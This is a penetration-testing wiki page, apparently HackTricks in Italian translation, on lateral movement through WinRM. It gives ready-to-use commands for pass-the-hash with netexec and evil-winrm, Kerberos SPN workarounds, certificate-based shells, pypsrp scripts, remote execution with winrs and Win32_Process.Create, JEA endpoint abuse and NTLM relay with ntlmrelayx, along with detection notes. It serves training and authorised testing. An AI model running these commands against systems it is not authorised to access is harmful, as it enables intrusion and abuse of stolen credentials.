# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM è uno dei trasporti più pratici per il **movimento laterale** negli ambienti Windows, perché offre una shell remota tramite **WS-Man/HTTP(S)** senza ricorrere a trucchi di creazione di servizi SMB. Se il target espone **5985/5986** e il tuo account è autorizzato a usare la gestione remota, spesso puoi passare rapidamente da «credenziali valide» a «shell interattiva».

Per **l'enumerazione di protocolli e servizi**, i listener, l'abilitazione di WinRM, `Invoke-Command` e l'uso generico del client, consulta:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Perché gli operatori apprezzano WinRM

- Usa **HTTP/HTTPS** anziché SMB/RPC, quindi spesso funziona dove l'esecuzione in stile PsExec è bloccata.
- Con **Kerberos**, evita di inviare credenziali riutilizzabili al target.
- Funziona bene con gli strumenti per **Windows**, **Linux** e **Python** (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- Il percorso interattivo di gestione remota di PowerShell avvia **`wsmprovhost.exe`** sul target nel contesto dell'utente autenticato, con un funzionamento diverso dall'esecuzione basata su servizi.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Modello di accesso e prerequisiti

In pratica, il successo del movimento laterale tramite WinRM dipende da **tre** fattori:

1. Il target ha un **listener WinRM** (`5985`/`5986`) e regole del firewall che consentono l'accesso.
2. L'account può **autenticarsi** all'endpoint.
3. L'account è autorizzato ad **aprire una sessione di gestione remota**.

Modi comuni per ottenere tale accesso:

- **Amministratore locale** sul target.
- Appartenenza al gruppo **Remote Management Users** nei sistemi più recenti o a **WinRMRemoteWMIUsers__** nei sistemi/componenti che ancora riconoscono tale gruppo.
- Diritti espliciti di gestione remota delegati tramite descrittori di sicurezza locali o modifiche alle ACL della gestione remota di PowerShell.

Se hai già il controllo di una macchina con diritti di amministratore, ricorda che puoi anche **delegare l'accesso a WinRM senza appartenere al gruppo degli amministratori** usando le tecniche descritte qui:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Insidie dell'autenticazione da considerare durante il movimento laterale

- **Kerberos richiede un nome host/FQDN**. Se ti connetti tramite IP, il client in genere ripiega su **NTLM/Negotiate**.
- Nei casi limite di **gruppo di lavoro** o di relazioni di trust tra domini, NTLM richiede comunemente **HTTPS** oppure che il target venga aggiunto a **TrustedHosts** sul client.
- Con **account locali** e Negotiate in un gruppo di lavoro, le restrizioni UAC per l'accesso remoto possono impedirne l'accesso, a meno che non si usi l'account Administrator predefinito o `LocalAccountTokenFilterPolicy=1`.
- La gestione remota di PowerShell usa per impostazione predefinita lo SPN **`HTTP/<host>`.** Negli ambienti in cui `HTTP/<host>` è già registrato per un altro account di servizio, Kerberos di WinRM può non funzionare e restituire `0x80090322`; usa uno SPN che includa la porta oppure passa a **`WSMAN/<host>`** se tale SPN è presente.<sup>[[3]](#references)</sup>

Se con il password spraying trovi credenziali valide, verificarle tramite WinRM è spesso il modo più rapido per capire se consentono di ottenere una shell:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Movimento laterale da Linux a Windows

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>NetExec / CrackMapExec per la verifica e l'esecuzione immediata

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Evil-WinRM per shell interattive

`evil-winrm` rimane l'opzione interattiva più comoda da Linux perché supporta **password**, **hash NT**, **ticket Kerberos**, **certificati client**, trasferimento di file e caricamento in memoria di PowerShell/.NET.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Caso limite degli SPN Kerberos: `HTTP` contro `WSMAN`

Quando lo SPN predefinito **`HTTP/<host>`** causa errori Kerberos, prova invece a richiedere/usare un ticket **`WSMAN/<host>`** . Questo può verificarsi in ambienti aziendali protetti o atipici, dove `HTTP/<host>` è già associato a un altro account di servizio.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

È utile anche dopo l'abuso di **RBCD / S4U** , quando hai forgiato o richiesto specificamente un ticket di servizio **WSMAN** invece di un ticket generico `HTTP`.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Autenticazione basata su certificato

WinRM supporta anche **l'autenticazione tramite certificato client**, ma il certificato deve essere mappato sul sistema di destinazione a un **account locale**. Dal punto di vista offensivo, è rilevante quando:

- hai sottratto/esportato un certificato client valido e la relativa chiave privata, già mappati per WinRM;
- hai abusato di **AD CS / Pass-the-Certificate** per ottenere un certificato per un'entità e poi passare a un altro percorso di autenticazione;
- operi in ambienti che evitano deliberatamente l'accesso remoto basato su password.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

L'autenticazione WinRM tramite certificato client è molto meno comune di quella tramite password/hash/Kerberos, ma, quando disponibile, può offrire un percorso di **movimento laterale senza password** che resiste alla rotazione delle password.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python / automazione con `pypsrp`

Se ti serve l'automazione anziché una shell per l'operatore, `pypsrp` offre WinRM/PSRP da Python, con supporto per **NTLM**, **autenticazione tramite certificato**, **Kerberos** e **CredSSP** .<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


Se ti serve un controllo più preciso rispetto al wrapper di alto livello `Client`, le API di livello inferiore `WSMan` + `RunspacePool` sono utili per due problemi comuni per gli operatori:

- forzare **`WSMAN`** come servizio/SPN Kerberos invece della previsione predefinita `HTTP` usata da molti client PowerShell;
- connettersi a un **endpoint PSRP non predefinito** , come una configurazione di sessione **JEA** / personalizzata, anziché a `Microsoft.PowerShell`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Gli endpoint PSRP personalizzati e JEA sono importanti nel movimento laterale

Un'autenticazione WinRM riuscita **non** significa sempre che si accede all'endpoint predefinito senza restrizioni `Microsoft.PowerShell`. Gli ambienti più strutturati possono esporre **configurazioni di sessione personalizzate** o endpoint **JEA** con ACL e modalità di esecuzione come utente specifiche.<sup>[[1]](#references)</sup>

Se hai già esecuzione di codice su un host Windows e vuoi capire quali interfacce di accesso remoto sono disponibili, enumera gli endpoint registrati:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Quando è disponibile un endpoint utile, specificane la destinazione invece di usare la shell predefinita:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Implicazioni pratiche offensive:

- Un endpoint **con restrizioni** può comunque bastare per il movimento laterale, se espone i cmdlet/le funzioni giusti per il controllo dei servizi, l'accesso ai file, la creazione di processi o l'esecuzione arbitraria di comandi .NET/esterni.
- Un ruolo **JEA configurato in modo errato** è particolarmente prezioso se espone comandi pericolosi come `Start-Process`, caratteri jolly troppo ampi, provider scrivibili o funzioni proxy personalizzate che consentono di aggirare le restrizioni previste.
- Gli endpoint basati su **account virtuali RunAs** o **gMSA** modificano il contesto di sicurezza effettivo dei comandi eseguiti. In particolare, un endpoint basato su gMSA può fornire **un'identità di rete al secondo hop** , anche quando una normale sessione WinRM incorrerebbe nel classico problema di delega.

Per un endpoint personalizzato con restrizioni, esamina separatamente le autorizzazioni effettive per i comandi e gli script: un elenco breve di `Get-Command` da solo non dimostra che non sia possibile eseguire un `.ps1` esistente. Le [funzionalità dei ruoli JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) controllano esplicitamente quali percorsi di script possono essere richiamati; altri endpoint personalizzati possono applicare regole di sessione diverse. Se uno script consentito usa un `SecureString` archiviato per creare credenziali per un altro host, un blob creato senza una chiave esplicita usa [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) e per la decrittografia richiede in genere il contesto dell'utente e del computer che lo proteggono. Prima di considerare il codice sorgente scrivibile o un blob copiato come una via di escalation tra host, verifica l'ACL dello script, le autorizzazioni di esecuzione, l'identità RunAs e i diritti delle credenziali sui sistemi a valle. Non stampare il valore protetto durante l'enumerazione passiva.

Per una funzione JEA personalizzata che accetta un percorso di file, esamina congiuntamente l'ACL dell'endpoint registrato, la funzionalità del ruolo associata e l'identità RunAs effettiva. Il chiamante può usare `NoLanguage`, mentre il corpo della funzione viene eseguito nella modalità linguaggio predefinita del sistema; inoltre, un account virtuale può avere privilegi di amministratore locale. Se la funzione verifica una directory consentita usando un prefisso di stringa semplice e poi legge il percorso fornito, i componenti `..` possono risolversi al di fuori di tale directory. Il confine è il percorso risolto nell'identità della funzione, non la modalità linguaggio del chiamante né il prefisso apparente. Verifica la funzione raggiungibile e la convalida del percorso finale prima di considerare un file `.psrc` o `.pssc` leggibile come una vulnerabilità di lettura di file con privilegi elevati. Consulta le indicazioni Microsoft sulle [funzionalità dei ruoli JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) e sulle [considerazioni sulla sicurezza](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations).

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Movimento laterale con WinRM nativo di Windows

### `winrs.exe`

`winrs.exe` è integrato ed è utile quando si desidera **eseguire comandi nativamente tramite WinRM** senza aprire una sessione interattiva di PowerShell Remoting:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

È facile dimenticare due opzioni, che in pratica sono importanti:

- Spesso `/noprofile` è necessario quando l'entità remota **non** è un amministratore locale.
- `/allowdelegate` consente alla shell remota di usare le tue credenziali su un **terzo host** (ad esempio, quando il comando deve accedere a `\\fileserver\share`).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

Dal punto di vista operativo, `winrs.exe` genera comunemente una catena di processi remoti simile a:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

È utile ricordarlo perché si differenzia dall'esecuzione basata su servizi e dalle sessioni PSRP interattive.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>`winrm.cmd` / COM WS-Man al posto di PowerShell Remoting

Puoi anche eseguire comandi tramite il **trasporto WinRM** senza `Enter-PSSession`, richiamando classi WMI su WS-Man. In questo modo il trasporto resta WinRM, mentre il meccanismo di esecuzione remota diventa **WMI `Win32_Process.Create`**:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Questo approccio è utile quando:

- La registrazione di PowerShell è sottoposta a un monitoraggio intenso.
- Vuoi il **trasporto WinRM** , ma non un flusso di lavoro classico di remoting PS.
- Stai sviluppando o utilizzando strumenti personalizzati basati sull'oggetto COM **`WSMan.Automation`** .

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>Relay NTLM verso WinRM (WS-Man)

Quando il relay SMB è bloccato dalla firma e il relay LDAP è limitato, **WS-Man/WinRM** può comunque essere un bersaglio di relay interessante. Le versioni moderne di `ntlmrelayx.py` includono **server relay WinRM** e possono inoltrare verso bersagli **`wsman://`** o **`winrms://`** .

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Due note pratiche:

- Il relay è più utile quando il bersaglio accetta **NTLM** e il principal inoltrato è autorizzato a usare WinRM.
- Il codice recente di Impacket gestisce in modo specifico le richieste **`WSMANIDENTIFY: unauthenticated`** , così le sonde simili a `Test-WSMan` non interrompono il flusso del relay.

Per i vincoli multi-hop dopo aver ottenuto una prima sessione WinRM, consulta:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>Note su OPSEC e rilevamento

- Il **remoting interattivo di PowerShell** in genere crea **`wsmprovhost.exe`** sul sistema di destinazione.
- **`winrs.exe`** crea comunemente **`winrshost.exe`** e poi il processo figlio richiesto.
- Gli endpoint **JEA** personalizzati possono eseguire azioni come account virtuali **`WinRM_VA_*`** o come **gMSA** configurati, modificando sia la telemetria sia il comportamento del secondo hop rispetto a una shell nel contesto di un utente normale.<sup>[[1]](#references)</sup>
- Aspettati telemetria di **accesso di rete** , eventi del servizio WinRM e registrazione operativa/script-block di PowerShell se usi PSRP invece di `cmd.exe` in modalità raw.
- Se ti serve un solo comando, `winrs.exe` o l'esecuzione WinRM una tantum possono generare meno segnali di una sessione di remoting interattiva di lunga durata.
- Se Kerberos è disponibile, preferisci **FQDN + Kerberos** invece di IP + NTLM, per ridurre sia i problemi di trust sia le scomode modifiche lato client a `TrustedHosts`.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Microsoft: considerazioni sulla sicurezza di JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [README di pypsrp](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: errore `0x80090322` durante la connessione di PowerShell a un server remoto tramite WinRM](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
